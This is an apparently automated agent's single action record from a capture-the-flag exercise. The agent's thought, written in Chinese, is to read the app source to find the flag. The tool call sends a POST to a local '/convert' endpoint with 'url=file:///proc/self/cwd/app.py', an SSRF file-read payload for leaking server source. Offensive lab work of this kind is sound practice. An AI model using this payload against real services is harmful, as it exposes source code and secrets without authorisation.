# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 读取app.py源码定位flag路径

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to /app/app.py if 302","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32838/convert\", \"method\": \"POST\", \"post-params\": \"url=file:///proc/self/cwd/app.py\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10}","human_readable_thought":"读取app.py源码定位flag路径","identifier":"ssrf_read_app_source","next_movements":[{"id":"ssrf_flag_correct_batch","op":"doing"}]}
```

